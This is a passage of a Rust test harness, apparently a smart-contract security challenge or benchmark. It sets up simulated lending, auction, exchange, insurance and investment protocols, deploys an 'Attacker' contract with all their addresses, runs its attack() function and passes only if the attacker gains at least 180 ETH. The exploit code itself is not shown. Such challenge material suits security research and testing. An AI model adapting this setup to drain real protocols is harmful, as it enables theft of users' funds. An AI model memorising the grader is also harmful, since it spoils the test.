        "lpNISC2",
    );

    // Read trio addresses
    let trio_count: U256 = factory.get_trio_count().view(&mut w)?;
    let mut managers = vec![];
    let mut pools_a = vec![];
    let mut pools_b = vec![];
    for i in 0..trio_count.to::<u64>() {
        let (mgr, pa, pb): (Address, Address, Address) =
            factory.get_trio(U256::from(i)).view(&mut w)?;
        managers.push(mgr);
        pools_a.push(pa);
        pools_b.push(pb);
    }
    assert_eq!(managers.len(), 2);

    let mgr0 = LendingManagerApi::at(managers[0]);
    let pa0 = LendingPoolApi::at(pools_a[0]);
    let pb0 = LendingPoolApi::at(pools_b[0]);
    let mgr1 = LendingManagerApi::at(managers[1]);
    let pa1 = LendingPoolApi::at(pools_a[1]);
    let pb1 = LendingPoolApi::at(pools_b[1]);

    // 6. Setup Trio 1
    let dep_usdc = U256::from(100_000u64) * U256::from(1_000_000u64);
    let dep_weth = U256::from(10u64) * ether(1);

    usdc.mint(lending_owner, dep_usdc)
        .from(usdc_owner)
        .send(&mut w)?;
    w.start_prank(lending_owner);
    usdc.approve(pa0.addr, dep_usdc).send(&mut w)?;
    pa0.deposit(dep_usdc, lending_owner).send(&mut w)?;
    w.stop_prank();
    mint_weth(&mut w, weth.addr, lending_owner, dep_weth)?;
    w.start_prank(lending_owner);
    weth.approve(pb0.addr, dep_weth).send(&mut w)?;
    pb0.deposit(dep_weth, lending_owner).send(&mut w)?;
    w.stop_prank();

    // lu0 deposits USDC, locks, borrows WETH
    usdc.mint(lu0, dep_usdc).from(usdc_owner).send(&mut w)?;
    let lock_amount = U256::from(90_000u64) * U256::from(1_000_000u64);
    w.start_prank(lu0);
    usdc.approve(pa0.addr, dep_usdc).send(&mut w)?;
    pa0.deposit(dep_usdc, lu0).send(&mut w)?;
    pa0.approve(mgr0.addr, lock_amount).send(&mut w)?;
    mgr0.lock_collateral(U256::ZERO, lock_amount).send(&mut w)?;
    mgr0.borrow(U256::from(1), parse_dec("4.2e18"))
        .send(&mut w)?;
    w.stop_prank();

    // 7. Setup Trio 2
    let dep_nisc = U256::from(100_000u64) * ether(1);
    usdc.mint(lending_owner, dep_usdc)
        .from(usdc_owner)
        .send(&mut w)?;
    w.start_prank(lending_owner);
    usdc.approve(pa1.addr, dep_usdc).send(&mut w)?;
    pa1.deposit(dep_usdc, lending_owner).send(&mut w)?;
    w.stop_prank();
    nisc.mint(lending_owner, dep_nisc)
        .from(nisc_owner)
        .send(&mut w)?;
    w.start_prank(lending_owner);
    nisc.approve(pb1.addr, dep_nisc).send(&mut w)?;
    pb1.deposit(dep_nisc, lending_owner).send(&mut w)?;
    w.stop_prank();

    // lu0 in trio2
    usdc.mint(lu0, dep_usdc).from(usdc_owner).send(&mut w)?;
    w.start_prank(lu0);
    usdc.approve(pa1.addr, dep_usdc).send(&mut w)?;
    pa1.deposit(dep_usdc, lu0).send(&mut w)?;
    pa1.approve(mgr1.addr, lock_amount).send(&mut w)?;
    mgr1.lock_collateral(U256::ZERO, lock_amount).send(&mut w)?;
    mgr1.borrow(U256::from(1), U256::from(50_000u64) * ether(1))
        .send(&mut w)?;
    w.stop_prank();

    // lu1 deposits NISC, locks, borrows USDC
    nisc.mint(lu1, dep_nisc).from(nisc_owner).send(&mut w)?;
    let nisc_lock = U256::from(90_000u64) * ether(1);
    w.start_prank(lu1);
    nisc.approve(pb1.addr, dep_nisc).send(&mut w)?;
    pb1.deposit(dep_nisc, lu1).send(&mut w)?;
    pb1.approve(mgr1.addr, nisc_lock).send(&mut w)?;
    mgr1.lock_collateral(U256::from(1), nisc_lock)
        .send(&mut w)?;
    mgr1.borrow(U256::ZERO, U256::from(15_000u64) * U256::from(1_000_000u64))
        .send(&mut w)?;
    w.stop_prank();

    // 8. Liquidation position
    oracle
        .set_price(weth.addr, parse_dec("4000e18"))
        .from(oracle_owner)
        .send(&mut w)?;
    let weth_dep = U256::from(60u64) * ether(1);
    mint_weth(&mut w, weth.addr, lu2, weth_dep)?;
    w.start_prank(lu2);
    weth.approve(pb0.addr, weth_dep).send(&mut w)?;
    pb0.deposit(weth_dep, lu2).send(&mut w)?;
    w.stop_prank();
    let bal = pb0.balance_of(lu2).view(&mut w)?;
    w.start_prank(lu2);
    pb0.approve(mgr0.addr, bal).send(&mut w)?;
    mgr0.lock_collateral(U256::from(1), bal).send(&mut w)?;
    mgr0.borrow(
        U256::ZERO,
        U256::from(100_000u64) * U256::from(1_000_000u64),
    )
    .send(&mut w)?;
    w.stop_prank();
    oracle
        .set_price(weth.addr, parse_dec("2000e18"))
        .from(oracle_owner)
        .send(&mut w)?;

    // 9. Auction
    let strat = w
        .deploy::<LendingPoolStrategyApi>(vec![pa0.addr.into_value()])
        .from(auction_owner)
        .name("LendingPoolStrategy")
        .exec()?;
    let av = w
        .deploy::<AuctionVaultApi>(vec![strat.addr.into_value()])
        .from(auction_owner)
        .name("AuctionVault")
        .exec()?;
    let am = w
        .deploy::<AuctionManagerApi>(vec![av.addr.into_value()])
        .from(auction_owner)
        .name("AuctionManager")
        .exec()?;

    av.set_auction_manager(am.addr)
        .sender(auction_owner)
        .send(&mut w)?;
    strat
        .set_auction_vault(av.addr)
        .sender(auction_owner)
        .send(&mut w)?;
    w.start_prank(auction_owner);
    for (token, name, sym) in [
        (usdc.addr, "Auction USDC", "aUSDC"),
        (nisc.addr, "Auction NISC", "aNISC"),
        (weth.addr, "Auction WETH", "aWETH"),
    ] {
        am.register_auction_token(token, name.into(), sym.into())
            .send(&mut w)?;
        am.approve_token(token).send(&mut w)?;
    }
    w.stop_prank();

    let auction_usdc = U256::from(100_000u64) * U256::from(1_000_000u64);
    usdc.mint(usdc_owner, auction_usdc)
        .from(usdc_owner)
        .send(&mut w)?;
    w.start_prank(usdc_owner);
    usdc.approve(am.addr, auction_usdc).send(&mut w)?;
    am.deposit_erc20(usdc.addr, auction_usdc).send(&mut w)?;
    w.stop_prank();
    let auction_nisc = U256::from(200_000u64) * ether(1);
    nisc.mint(nisc_owner, auction_nisc)
        .from(nisc_owner)
        .send(&mut w)?;
    w.start_prank(nisc_owner);
    nisc.approve(am.addr, auction_nisc).send(&mut w)?;
    am.deposit_erc20(nisc.addr, auction_nisc).send(&mut w)?;
    w.stop_prank();
    am.invest_in_strategy(usdc.addr, auction_usdc)
        .from(auction_owner)
        .send(&mut w)?;

    // Approve tickets (advance 4h before first approve)
    lottery
        .approve(am.addr, U256::ZERO)
        .from(tb0)
        .delay(U256::from(4 * 3600))
        .send(&mut w)?;
    lottery
        .approve(am.addr, U256::from(1))
        .from(tb1)
        .send(&mut w)?;
    lottery
        .approve(am.addr, U256::from(2))
        .from(tb2)
        .send(&mut w)?;

    // Create auctions
    let two_days = U256::from(2 * 86400);
    let ten_days = U256::from(10 * 86400);
    let five_days = U256::from(5 * 86400);
    am.create_auction(
        lottery.addr,
        U256::ZERO,
        U256::from(180_000u64) * U256::from(1_000_000u64),
        U256::from(200_000u64) * U256::from(1_000_000u64),
        usdc.addr,
        two_days,
    )
    .from(tb0)
    .send(&mut w)?;
    am.create_dutch_auction(
        lottery.addr,
        U256::from(1),
        U256::from(2_000_000u64) * ether(1),
        U256::from(250_000u64) * ether(1),
        nisc.addr,
        ten_days,
    )
    .from(tb1)
    .send(&mut w)?;
    am.create_dutch_auction(
        lottery.addr,
        U256::from(2),
        U256::from(2_000_000u64) * ether(1),
        U256::from(200_000u64) * ether(1),
        nisc.addr,
        five_days,
    )
    .from(tb2)
    .delay(U256::from(3600)) // +1h between tb1 and tb2 auctions
    .send(&mut w)?;

    // 10. Exchange
    let ev = w
        .deploy::<ExchangeVaultApi>(vec![
            exchange_owner.into_value(),
            U256::from(3).into_value(),
        ])
        .from(exchange_owner)
        .name("ExchangeVault")
        .exec()?;
    let ph = w
        .deploy::<PoolHelperApi>(vec![ev.addr.into_value()])
        .from(exchange_owner)
        .name("PoolHelper")
        .exec()?;

    // Approve tokens for poolHelper
    w.start_prank(exchange_owner);
    usdc.approve(ph.addr, U256::MAX).send(&mut w)?;
    nisc.approve(ph.addr, U256::MAX).send(&mut w)?;
    weth.approve(ph.addr, U256::MAX).send(&mut w)?;
    w.stop_prank();

    // Create exchange pool helper
    let create_exchange_pool = |w: &mut World,
                                token_a: Address,
                                token_b: Address,
                                amount_a: U256,
                                amount_b: U256,
                                pool_name: &str|
     -> EngineResult<Address> {
        let (token0, token1, amount0, amount1) = if token_a < token_b {
            (token_a, token_b, amount_a, amount_b)
        } else {
            (token_b, token_a, amount_b, amount_a)
        };
        let pool_addr = w
            .deploy::<ProductPoolApi>(vec![
                token0.into_value(),
                token1.into_value(),
                pool_name.into_value(),
            ])
            .from(exchange_owner)
            .name(pool_name)
            .exec()?
            .addr;

        // Register pool
        ev.register_pool(pool_addr, vec![token0, token1].into_value())
            .from(exchange_owner)
            .send(w)?;

        // Get fee info
        let vault_fee = ev.fee().view(w).unwrap_or(U256::from(3));
        let percent_divisor = ev.percent_divisor().view(w).unwrap_or(U256::from(1000));

        let total0 = amount0 + (amount0 * vault_fee) / percent_divisor;
        let total1 = amount1 + (amount1 * vault_fee) / percent_divisor;

        mint_token(
            w,
            token0,
            usdc.addr,
            weth.addr,
            usdc_owner,
            nisc_owner,
            exchange_owner,
            total0,
        )?;
        mint_token(
            w,
            token1,
            usdc.addr,
            weth.addr,
            usdc_owner,
            nisc_owner,
            exchange_owner,
            total1,
        )?;

        // Supply liquidity via poolHelper
        ph.supply_liquidity(
            pool_addr,
            vec![amount0, amount1].into_value(),
            exchange_owner,
        )
        .from(exchange_owner)
        .send(w)?;

        Ok(pool_addr)
    };

    let usdc_weth_pool = create_exchange_pool(
        &mut w,
        usdc.addr,
        weth.addr,
        U256::from(2_000_000u64) * U256::from(1_000_000u64),
        U256::from(1_000u64) * ether(1),
        "USDC/WETH Pool",
    )?;
    let usdc_nisc_pool = create_exchange_pool(
        &mut w,
        usdc.addr,
        nisc.addr,
        U256::from(50_000u64) * U256::from(1_000_000u64),
        U256::from(200_000u64) * ether(1),
        "USDC/NISC Pool",
    )?;

    // Execute swaps
    w.start_prank(exchange_user0);
    usdc.approve(ph.addr, U256::MAX).send(&mut w)?;
    nisc.approve(ph.addr, U256::MAX).send(&mut w)?;
    w.stop_prank();

    let vault_fee = ev.fee().view(&mut w).unwrap_or(U256::from(3));
    let percent_divisor = ev
        .percent_divisor()
        .view(&mut w)
        .unwrap_or(U256::from(1000));

    let swap1_usdc = U256::from(10_000u64) * U256::from(1_000_000u64);
    let swap2_nisc = U256::from(1_000u64) * ether(1);
    usdc.mint(
        exchange_user0,
        swap1_usdc + (swap1_usdc * vault_fee) / percent_divisor,
    )
    .from(usdc_owner)
    .send(&mut w)?;
    nisc.mint(
        exchange_user0,
        swap2_nisc + (swap2_nisc * vault_fee) / percent_divisor,
    )
    .from(nisc_owner)
    .send(&mut w)?;

    // Swaps via poolHelper
    ph.swap(
        usdc_weth_pool,
        usdc.addr,
        weth.addr,
        swap1_usdc,
        U256::ZERO,
        exchange_user0,
    )
    .sender(exchange_user0)
    .send(&mut w)?;
    ph.swap(
        usdc_nisc_pool,
        nisc.addr,
        usdc.addr,
        swap2_nisc,
        U256::ZERO,
        exchange_user0,
    )
    .sender(exchange_user0)
    .send(&mut w)?;

    // 11. Community Insurance
    let supported_assets = Value::Array(vec![
        usdc.addr.into_value(),
        nisc.addr.into_value(),
        weth.addr.into_value(),
    ]);
    let rd = w
        .deploy::<RewardDistributorApi>(vec![
            lending_owner.into_value(),
            usdc.addr.into_value(),
            U256::from(1_000_000u64).into_value(),
            (U256::from(10u64) * ether(1)).into_value(),
        ])
        .from(lending_owner)
        .name("RewardDistributor")
        .exec()?;
    let ci = w
        .deploy::<CommunityInsuranceApi>(vec![
            "Community Insurance".into_value(),
            "CI".into_value(),
            factory.addr.into_value(),
            rd.addr.into_value(),
            supported_assets.clone(),
            U256::from(24 * 3600).into_value(),
            (U256::from(100u64) * U256::from(1_000_000u64)).into_value(),
        ])
        .from(lending_owner)
        .name("CommunityInsurance")
        .exec()?;
    rd.set_community_insurance(ci.addr)
        .from(lending_owner)
        .send(&mut w)?;

    // Fund distributor
    let fund_amount = U256::from(120_000u64) * U256::from(1_000_000u64);
    usdc.mint(lending_owner, fund_amount)
        .from(usdc_owner)
        .send(&mut w)?;
    w.start_prank(lending_owner);
    usdc.approve(rd.addr, fund_amount).send(&mut w)?;
    rd.fund(fund_amount).send(&mut w)?;
    w.stop_prank();

    // Deposit into CI
    let usdc_deposit_ci = U256::from(40_000u64) * U256::from(1_000_000u64);
    let weth_deposit_ci =
        (usdc_deposit_ci * U256::from(10u64).pow(U256::from(30))) / parse_dec("2000e18");
    let nisc_deposit_ci =
        (usdc_deposit_ci * U256::from(10u64).pow(U256::from(30))) / parse_dec("0.25e18");

    usdc.mint(ci_depositor, usdc_deposit_ci)
        .from(usdc_owner)
        .send(&mut w)?;
    nisc.mint(ci_depositor, nisc_deposit_ci)
        .from(nisc_owner)
        .send(&mut w)?;
    mint_weth(&mut w, weth.addr, ci_depositor, weth_deposit_ci)?;

    w.start_prank(ci_depositor);
    usdc.approve(ci.addr, usdc_deposit_ci).send(&mut w)?;
    nisc.approve(ci.addr, nisc_deposit_ci).send(&mut w)?;
    weth.approve(ci.addr, weth_deposit_ci).send(&mut w)?;
    w.stop_prank();
    let ci_amounts = Value::Array(vec![
        usdc_deposit_ci.into_value(),
        nisc_deposit_ci.into_value(),
        weth_deposit_ci.into_value(),
    ]);
    ci.deposit(ci_amounts).sender(ci_depositor).send(&mut w)?;

    // 12. Investment
    let inv_f = w
        .deploy::<InvestmentVaultFactoryApi>(vec![])
        .from(investment_owner)
        .name("InvestmentVaultFactory")
        .exec()?;

    // Create investment vaults
    let vault1_addr = inv_f
        .create_investment_vault(
            usdc.addr,
            "USDC Investment Vault 1".into(),
            "iUSDC1".into(),
            U256::from(24 * 3600),
        )
        .sender(investment_owner)
        .send(&mut w)?;
    let vault2_addr = inv_f
        .create_investment_vault(
            usdc.addr,
            "USDC Investment Vault 2".into(),
            "iUSDC2".into(),
            U256::from(24 * 3600),
        )
        .sender(investment_owner)
        .send(&mut w)?;

    let v1 = InvestmentVaultApi::at(vault1_addr);
    let v2 = InvestmentVaultApi::at(vault2_addr);

    // Get idle market
    let idle_market_addr: Address = inv_f.idle_markets(usdc.addr).view(&mut w)?;

    // Submit and accept markets
    let cap = U256::from(50_000u64) * U256::from(1_000_000u64);
    w.start_prank(investment_owner);
    v1.submit_market_addition(pools_a[0], cap).send(&mut w)?;
    v1.submit_market_addition(pools_a[1], cap).send(&mut w)?;
    v2.submit_market_addition(pools_a[1], cap).send(&mut w)?;
    v2.submit_market_addition(pools_a[0], cap).send(&mut w)?;
    w.stop_prank();

    w.start_prank(investment_owner);
    w.ctx.block.timestamp += U256::from(24 * 3600);
    v1.accept_market_addition(pools_a[0]).send(&mut w)?;
    v1.accept_market_addition(pools_a[1]).send(&mut w)?;
    v2.accept_market_addition(pools_a[1]).send(&mut w)?;
    v2.accept_market_addition(pools_a[0]).send(&mut w)?;
    w.stop_prank();

    // Investment deposits
    let inv_deposit = U256::from(60_000u64) * U256::from(1_000_000u64);
    usdc.mint(inv_user0, inv_deposit)
        .from(usdc_owner)
        .send(&mut w)?;
    w.start_prank(inv_user0);
    usdc.approve(vault1_addr, inv_deposit).send(&mut w)?;
    v1.deposit(inv_deposit, inv_user0).send(&mut w)?;
    w.stop_prank();
    usdc.mint(inv_user1, inv_deposit)
        .from(usdc_owner)
        .send(&mut w)?;
    w.start_prank(inv_user1);
    usdc.approve(vault2_addr, inv_deposit).send(&mut w)?;
    v2.deposit(inv_deposit, inv_user1).send(&mut w)?;
    w.stop_prank();

    // Reallocate
    let alloc1 = vec![
        (pools_a[0], U256::from(40_000u64) * U256::from(1_000_000u64)).into_value(),
        (pools_a[1], U256::from(15_000u64) * U256::from(1_000_000u64)).into_value(),
        (idle_market_addr, U256::MAX).into_value(),
    ]
    .into_value();
    let alloc2 = vec![
        (pools_a[1], U256::from(15_000u64) * U256::from(1_000_000u64)).into_value(),
        (pools_a[0], U256::from(40_000u64) * U256::from(1_000_000u64)).into_value(),
        (idle_market_addr, U256::MAX).into_value(),
    ]
    .into_value();

    v1.reallocate(alloc1)
        .sender(investment_owner)
        .send(&mut w)?;
    v2.reallocate(alloc2)
        .sender(investment_owner)
        .send(&mut w)?;

    // 13. Advance 5 hours
    w.ctx.block.timestamp += U256::from(5 * 3600);

    // =========================================================================
    // DEPLOY AND RUN ATTACK — using #[rt_contract] Attacker
    // =========================================================================
    let atk = w
        .deploy::<AttackerApi>(vec![
            attacker.into_value(),
            usdc.addr.into_value(),
            nisc.addr.into_value(),
            weth.addr.into_value(),
            lottery.addr.into_value(),
            lext.addr.into_value(),
            av.addr.into_value(),
            am.addr.into_value(),
            strat.addr.into_value(),
            ev.addr.into_value(),
            usdc_weth_pool.into_value(),
            usdc_nisc_pool.into_value(),
            oracle.addr.into_value(),
            factory.addr.into_value(),
            managers[0].into_value(),
            managers[1].into_value(),
            pools_a[0].into_value(),
            pools_a[1].into_value(),
            pools_b[0].into_value(),
            pools_b[1].into_value(),
            flash.addr.into_value(),
            inv_f.addr.into_value(),
            idle_market_addr.into_value(),
            vault1_addr.into_value(),
            vault2_addr.into_value(),
            ci.addr.into_value(),
            rd.addr.into_value(),
        ])
        .from(attacker)
        .name("Attacker")
        .exec()?;

    // Transfer 1 ETH to attack contract
    let one_eth = ether(1);
    let bal = w.ctx.get_balance(attacker);
    w.ctx.set_balance(attacker, bal - one_eth);
    w.ctx.set_balance(atk.addr, one_eth);

    // Record before
    let usdc_before = usdc.balance_of(attacker).view(&mut w)?;
    let nisc_before = nisc.balance_of(attacker).view(&mut w)?;
    let weth_before = weth.balance_of(attacker).view(&mut w)?;
    let eth_before = w.ctx.get_balance(attacker);

    // Run attack
    atk.attack().from(attacker).send(&mut w)?;

    // Record after
    let usdc_after = usdc.balance_of(attacker).view(&mut w)?;
    let nisc_after = nisc.balance_of(attacker).view(&mut w)?;
    let weth_after = weth.balance_of(attacker).view(&mut w)?;
    let eth_after = w.ctx.get_balance(attacker);

    // Score
    let one_e18 = U256::from(10u64).pow(U256::from(18));
    let two_thousand_e6 = U256::from(2000u64) * U256::from(10u64).pow(U256::from(6));
    let eight_thousand_e18 = U256::from(8000u64) * one_e18;

    println!("\n=== BALANCE DELTAS ===");
    println!(
        "ETH:  after={} before={} delta={}",
        eth_after,
        eth_before,
        eth_after - eth_before
    );
    println!(
        "WETH: after={} before={} delta={}",
        weth_after,
        weth_before,
        weth_after - weth_before
    );
    println!(
        "USDC: after={} before={} delta={}",
        usdc_after,
        usdc_before,
        usdc_after - usdc_before
    );
    println!(
        "NISC: after={} before={} delta={}",
        nisc_after,
        nisc_before,
        nisc_after - nisc_before
    );

    let eth_component = eth_after - eth_before;
    let weth_component = weth_after - weth_before;
    let usdc_component = (usdc_after - usdc_before) * one_e18 / two_thousand_e6;
    let nisc_component = (nisc_after - nisc_before) * one_e18 / eight_thousand_e18;
    println!("\n=== SCORE COMPONENTS (wei) ===");
    println!("ETH  component: {}", eth_component);
    println!("WETH component: {}", weth_component);
    println!("USDC component: {}", usdc_component);
    println!("NISC component: {}", nisc_component);

    let score_wei = eth_component + weth_component + usdc_component + nisc_component;

    let score_eth = score_wei / one_e18;
    println!("\nScore: {} ETH ({} wei)", score_eth, score_wei);
    assert!(
        score_eth >= U256::from(180),
        "Expected >= 180 ETH, got {}",
        score_eth
    );
    Ok(())
}
